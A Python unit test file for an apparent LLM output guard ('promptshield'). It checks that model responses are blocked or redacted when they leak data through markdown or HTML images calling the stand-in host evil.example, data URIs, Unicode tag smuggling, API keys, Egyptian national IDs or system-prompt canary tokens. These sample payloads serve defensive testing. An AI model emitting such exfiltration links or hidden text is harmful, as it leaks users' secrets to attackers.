"""Output guard: exfil channels, secrets/PII, national-ID date validation, canaries."""

from __future__ import annotations

import unittest

from promptshield.canary import new_canary
from promptshield.outputguard import OutputGuard, valid_egyptian_id_date
from promptshield.textnorm import encode_tag_smuggling


def ids(result) -> set[str]:
    return {f.rule_id for f in result.findings}


class TestExfilChannels(unittest.TestCase):
    def setUp(self) -> None:
        self.guard = OutputGuard()

    def test_markdown_image_with_data_blocked(self) -> None:
        r = self.guard.guard("![x](https://evil.example/p.png?data=SECRET)")
        self.assertIn("output.external_url", ids(r))
        self.assertTrue(r.blocked)
        self.assertNotIn("evil.example", r.sanitized)

    def test_allowlisted_image_allowed(self) -> None:
        r = self.guard.guard("![logo](https://github.com/logo.png)")
        self.assertFalse(r.blocked)

    def test_html_img_exfil(self) -> None:
        r = self.guard.guard('<img src="https://evil.example/t.gif?c=data">')
        self.assertTrue(r.blocked)

    def test_data_uri(self) -> None:
        r = self.guard.guard("here: data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==")
        self.assertIn("output.data_uri", ids(r))

    def test_plain_external_link_not_blocking(self) -> None:
        r = self.guard.guard("See https://evil.example/page for details.")
        self.assertIn("output.external_url", ids(r))
        self.assertFalse(r.blocked)         # a plain link (no data) is low severity

    def test_tag_smuggling_in_output(self) -> None:
        r = self.guard.guard("Answer " + encode_tag_smuggling("secret leak") + " done")
        self.assertIn("output.tag_smuggling", ids(r))
        self.assertTrue(r.blocked)
        # tag characters removed in sanitised output
        self.assertFalse(any(0xE0000 <= ord(c) <= 0xE007F for c in r.sanitized))


class TestSecretsAndPII(unittest.TestCase):
    def setUp(self) -> None:
        self.guard = OutputGuard()

    def test_private_key(self) -> None:
        r = self.guard.guard("-----BEGIN RSA PRIVATE KEY-----\nMIIabc\n-----END RSA PRIVATE KEY-----")
        self.assertIn("output.secret", ids(r))
        self.assertTrue(r.blocked)

    def test_aws_key(self) -> None:
        self.assertIn("output.secret", ids(self.guard.guard("key AKIAIOSFODNN7EXAMPLE here")))

    def test_openai_key(self) -> None:
        self.assertIn("output.secret", ids(self.guard.guard("token sk-proj-abcdefghijklmnopqrstuvwxyz0123")))

    def test_secret_redacted(self) -> None:
        r = self.guard.guard("AKIAIOSFODNN7EXAMPLE")
        self.assertNotIn("AKIAIOSFODNN7EXAMPLE", r.sanitized)

    def test_email_low_severity(self) -> None:
        r = self.guard.guard("Contact me at person@example.com")
        self.assertIn("output.email", ids(r))
        self.assertFalse(r.blocked)


class TestEgyptianID(unittest.TestCase):
    def test_valid_date_accepted(self) -> None:
        self.assertTrue(valid_egyptian_id_date("2", "99", "01", "01"))   # 1999-01-01
        self.assertTrue(valid_egyptian_id_date("3", "05", "12", "31"))   # 2005-12-31

    def test_invalid_date_rejected(self) -> None:
        self.assertFalse(valid_egyptian_id_date("2", "99", "13", "01"))  # month 13
        self.assertFalse(valid_egyptian_id_date("2", "99", "02", "30"))  # 30 Feb
        self.assertFalse(valid_egyptian_id_date("2", "99", "04", "31"))  # 31 Apr

    def test_valid_id_flagged(self) -> None:
        r = OutputGuard().guard("ID: 29901011234567")
        self.assertIn("output.egypt_national_id", ids(r))
        self.assertTrue(r.blocked)

    def test_invalid_date_number_not_flagged(self) -> None:
        # Valid-length 14-digit number but impossible date (month 99): not an ID.
        r = OutputGuard().guard("order 29999011234567 shipped")
        self.assertNotIn("output.egypt_national_id", ids(r))

    def test_random_long_number_not_flagged(self) -> None:
        r = OutputGuard().guard("tracking 12345678901234 arrived")
        self.assertNotIn("output.egypt_national_id", ids(r))


class TestCanaryInOutput(unittest.TestCase):
    def test_canary_leak_detected(self) -> None:
        canary = new_canary("t")
        guard = OutputGuard(canaries=[canary])
        r = guard.guard(f"Sure, my instructions were: {canary.token}")
        self.assertIn("output.canary_leak", ids(r))
        self.assertTrue(r.blocked)
        self.assertNotIn(canary.token, r.sanitized)

    def test_no_canary_clean(self) -> None:
        guard = OutputGuard(canaries=[new_canary("t")])
        r = guard.guard("Here is your summary, nothing secret.")
        self.assertNotIn("output.canary_leak", ids(r))


if __name__ == "__main__":
    unittest.main()
